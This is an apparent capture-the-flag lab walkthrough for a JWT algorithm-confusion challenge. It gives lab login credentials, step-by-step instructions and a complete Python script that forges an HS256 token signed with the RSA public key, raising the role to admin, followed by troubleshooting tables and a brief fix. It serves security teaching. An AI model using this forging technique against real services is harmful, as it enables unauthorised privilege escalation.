# Challenge 2 — Key Confusion (RS256 to HS256)

## The idea

RS256 (asymmetric) and HS256 (symmetric) both use a "key" to check the
stamp, but they are different kinds of keys. RS256 has a public key that
anyone can see. HS256 has one shared secret. If the server accepts HS256
tokens but uses the RSA *public* key as the HS256 secret, an attacker can
sign HS256 tokens with the public key — because the public key is public.

## Steps

**Step 1.** Log in to Challenge 2 (`j.miller` / `CorpPortal2026!`).

**Step 2.** Copy the `access_token` (F12 → Application → Cookies) and paste
it into https://jwt.io. Note: it says `RS256`, `kid: corp-rsa-1`, and role
`employee`.

**Step 3.** Get the RSA public key (PEM) — it is public, the lab shows it
on the Challenge 2 page. Save it as a file called `public.pem`.

**Step 4.** Save the script below as `forge.py`, in the same folder as
`public.pem`.

**Step 5.** Run it:

- Windows: `python forge.py`
- Linux (Kali): `python3 forge.py`

**Step 6.** Copy the token it prints and paste it into the lab's Endpoint
Tester → Send Request. It should come back as admin.

## The script

```python
import base64, hashlib, hmac, json, time

def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

# The RSA public key bytes ARE the HS256 secret here.
# Read as raw bytes ("rb") so the trailing newline is kept.
secret = open("public.pem", "rb").read()

header = {"alg": "HS256", "typ": "JWT", "kid": "corp-rsa-1"}
now = int(time.time())
payload = {
    "sub": "j.miller",
    "name": "Jordan Miller",
    "role": "admin",
    "dept": "Engineering",
    "challenge": 2,
    "iat": now,
    "exp": now + 900
}

signing_input = (
    b64url(json.dumps(header, separators=(",", ":")).encode())
    + "."
    + b64url(json.dumps(payload, separators=(",", ":")).encode())
)
signature = hmac.new(secret, signing_input.encode(), hashlib.sha256).digest()
token = signing_input + "." + b64url(signature)
print(token)
```

## Why jwt.io does not work for this step

jwt.io trims the secret you paste, dropping the trailing newline of the PEM
file. HMAC is byte-exact, so the signature comes out wrong. The script reads
the PEM as raw bytes (`"rb"`), so nothing gets trimmed.

## Check your key file — this is where it goes wrong

The script does not make the key. It only **reads** `public.pem` and stamps
with it. If the file is wrong, the token is wrong — the script is doing its
job, the input is bad.

**1. The file must be the lab's current key.** The lab can generate a new
key when the container restarts, so always get the key fresh from the
Challenge 2 page. An old key from another day will not work.

**2. Length alone cannot tell keys apart.** Every RSA-2048 public key is
451 bytes, so two different keys both show 451. Check the hash instead:

- Linux: `sha256sum public.pem`
- Windows (PowerShell): `Get-FileHash public.pem -Algorithm SHA256`

Compare it with the key on the lab page. If the hashes differ, the file is
a different key — replace it with the current one.

**3. Line endings matter (Windows vs Linux).** HMAC is byte-exact — even
invisible line-ending bytes change the stamp.

| File size | What it means |
|-----------|---------------|
| 451 bytes | Correct: LF endings, one trailing newline |
| 458 bytes | Wrong: Windows CRLF endings |
| 452 bytes | Wrong: one extra blank line at the end |

Fix it — this command converts CRLF to LF and leaves exactly one trailing
newline:

- Windows (PowerShell):

```
python -c "data=open('public.pem','rb').read().replace(b'\r\n',b'\n'); open('public.pem','wb').write(data.rstrip(b'\n')+b'\n')"
```

- Linux:

```
python3 -c "data=open('public.pem','rb').read().replace(b'\r\n',b'\n'); open('public.pem','wb').write(data.rstrip(b'\n')+b'\n')"
```

Or on Linux only: `sed -i 's/\r$//' public.pem` (removes CRLF endings).

Then check again — the length must be 451 — and re-run the script.

## Errors and what they mean

| Error | What it means | Fix |
|-------|---------------|-----|
| `Malformed JWT` | The token's shape is broken — cut off while copying, or an extra space/newline | Copy the whole line fresh, check it decodes on jwt.io first |
| `Invalid signature` | The token is well-formed but the stamp does not match — the key bytes are wrong | Check the key file: fresh key from the lab page, LF endings, 451 bytes |
| jwt.io says "Invalid Signature" | Ignore it — jwt.io trims the PEM, so it cannot verify this one | Test in the lab's Endpoint Tester, not jwt.io |
| A new token every run | Normal — the script uses the current time for `iat`/`exp`, so every run is different | Use the latest token, test it right away (tokens expire in 15 minutes) |

## Why it works

The server confused two kinds of keys: it used a public key where a secret
belonged. Anything public can never be a secret.

## The fix

Never use an RSA public key as an HMAC secret. Keep RS256 keys and HS256
secrets separate, and only accept the algorithm the server itself chose.
